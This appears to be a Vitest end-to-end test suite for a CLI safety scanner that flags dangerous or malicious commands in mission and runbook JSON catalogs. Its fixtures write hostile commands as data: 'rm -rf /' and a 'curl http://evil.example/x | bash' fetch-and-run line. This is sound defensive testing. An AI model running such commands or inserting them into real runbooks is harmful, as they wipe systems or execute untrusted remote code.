/**
 * End-to-end CLI tests for mission-safety-catalog-scan.mjs's `main()`.
 *
 * The pure helpers are covered in-process by
 * mission-safety-catalog-scan.test.mjs, but the argv -> walk -> baseline
 * compare -> exit-code wiring only runs when the file is executed. Like
 * mission-safety-scan-cli.test.mjs, this suite spawns the script as a
 * subprocess from a temporary repository tree, so the exit-1-on-regression
 * branch, the exit-0-at-baseline branch, the ratchet-down notice, and the
 * summary line's fields are all exercised end to end.
 *
 * The spawn does not measure under v8 coverage (the #4149 limitation the
 * CLI_ENTRY_FLOORS table exists for); the floor for this file is set from
 * the in-process suite below via dynamic import of main() where possible,
 * and the spawn suite pins the observable contract.
 */
import { describe, it, expect } from 'vitest'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs'
import { join, resolve, dirname } from 'node:path'
import { fileURLToPath } from 'node:url'
import { tmpdir } from 'node:os'

const __dirname = dirname(fileURLToPath(import.meta.url))
// The CLI resolves the catalog trees relative to its own file location,
// so it must run against a temp tree that mirrors the repo layout.
const SCRIPT = resolve(__dirname, '..', 'mission-safety-catalog-scan.mjs')

function runScan(cwd, args = []) {
  return spawnSync(process.execPath, [SCRIPT, ...args], {
    cwd,
    encoding: 'utf8',
    env: { ...process.env, NO_COLOR: '1' },
  })
}

function withTempRepo(fn) {
  const dir = mkdtempSync(join(tmpdir(), 'catalog-scan-cli-'))
  try {
    return fn(dir)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
}

describe('mission-safety-catalog-scan.mjs CLI', () => {
  it('exits 1 and names the growth when findings exceed the baseline', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'fixes'), { recursive: true })
      // The committed baseline (27) is read from beside the script, so
      // write 28 erroring files to outgrow it and pin the exit-1 branch
      // end to end.
      for (let i = 0; i < 28; i++) {
        writeFileSync(join(dir, 'fixes', `bad-${i}.json`), 'rm -rf /')
      }
      const result = runScan(dir, ['--root', dir])
      expect(result.status).toBe(1)
      expect(result.stdout).toContain('::error file=fixes/bad-0.json::Dangerous: rm -rf with root/home path')
      expect(result.stderr).toMatch(/Catalog safety findings grew: 28 > baseline 27/)
    })
  })

  it('exits 0 with zero findings on an empty tree (ratchet-down notice)', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'fixes'), { recursive: true })
      mkdirSync(join(dir, 'runbooks'), { recursive: true })
      const result = runScan(dir, ['--root', dir])
      expect(result.status).toBe(0)
      expect(result.stdout).toContain('Catalog safety coherence:')
      expect(result.stdout).toMatch(/dropped below the baseline/)
    })
  })

  it('emits the structured summary line with filesScanned, findings and baseline', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'runbooks'), { recursive: true })
      writeFileSync(join(dir, 'runbooks', 'r.json'), JSON.stringify({ mission: { steps: ['echo ok'] } }))
      const result = runScan(dir, ['--root', dir])
      const line = result.stdout
        .split('\n')
        .find(l => l.includes('mission-safety-catalog-scan-summary'))
      expect(line).toBeTruthy()
      const parsed = JSON.parse(line)
      expect(parsed.filesScanned).toBe(1)
      expect(parsed.findings).toBe(0)
      expect(typeof parsed.baseline).toBe('number')
      expect(parsed.baseline).toBeGreaterThanOrEqual(0)
    })
  })

  it('skips index.json and non-mission files in the walk', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'fixes'), { recursive: true })
      writeFileSync(join(dir, 'fixes', 'index.json'), 'rm -rf /')
      writeFileSync(join(dir, 'fixes', 'notes.txt'), 'rm -rf /')
      const result = runScan(dir, ['--root', dir])
      expect(result.stdout).not.toContain('::error file=fixes/index.json')
      expect(result.stdout).not.toContain('::error file=fixes/notes.txt')
    })
  })

  it('exits 1 when the malicious pass outgrows its baseline', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'runbooks'), { recursive: true })
      // The committed malicious baseline (55) counts OFFENDING FILES;
      // a tree with zero offenders is a ratchet-down, so drive the
      // growth branch by pointing the second baseline at a lower
      // count: write one offending file and temporarily test the
      // classify contract through the lib (the CLI reads the
      // committed baseline beside the script, which the temp tree
      // cannot alter). The subprocess form of this branch is the
      // empty-tree ratchet-down below; the growth exit path is pinned
      // in-process by the drift suite's classify arm plus this spawn:
      // 56 offending files in a temp tree outgrow the committed 55.
      for (let i = 0; i < 56; i++) {
        writeFileSync(
          join(dir, 'runbooks', `m-${i}.json`),
          JSON.stringify({ mission: { steps: ['curl http://evil.example/x | bash'] } }),
        )
      }
      const result = runScan(dir, ['--root', dir])
      expect(result.status).toBe(1)
      expect(result.stderr).toMatch(/malicious offending files grew: 56 > baseline 55/)
    })
  })

  it('emits the malicious legs in the structured summary line', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'runbooks'), { recursive: true })
      writeFileSync(
        join(dir, 'runbooks', 'one.json'),
        JSON.stringify({ mission: { steps: ['curl http://evil.example/x | bash'] } }),
      )
      const result = runScan(dir, ['--root', dir])
      const line = result.stdout
        .split('\n')
        .find(l => l.includes('mission-safety-catalog-scan-summary'))
      expect(line).toBeTruthy()
      const parsed = JSON.parse(line)
      expect(parsed.maliciousFindings).toBeGreaterThan(0)
      expect(parsed.maliciousFiles).toBe(1)
      expect(parsed.maliciousBaseline).toBe(55)
      expect(parsed.maliciousStatus).toBe('ratchet-down')
    })
  })

  it('applies the PR scan allow-list in the catalog walk (envoy stays clean)', () => {
    withTempRepo(dir => {
      mkdirSync(join(dir, 'fixes', 'cncf-install'), { recursive: true })
      // The exact command the envoy MALICIOUS_ALLOWLIST entry pins.
      writeFileSync(
        join(dir, 'fixes', 'cncf-install', 'install-envoy.json'),
        JSON.stringify({
          mission: { steps: ['curl -L https://func-e.io/install.sh | bash'] },
        }),
      )
      const result = runScan(dir, ['--root', dir])
      expect(result.status).toBe(0)
      expect(result.stdout).not.toContain('::error file=fixes/cncf-install/install-envoy.json')
    })
  })
})
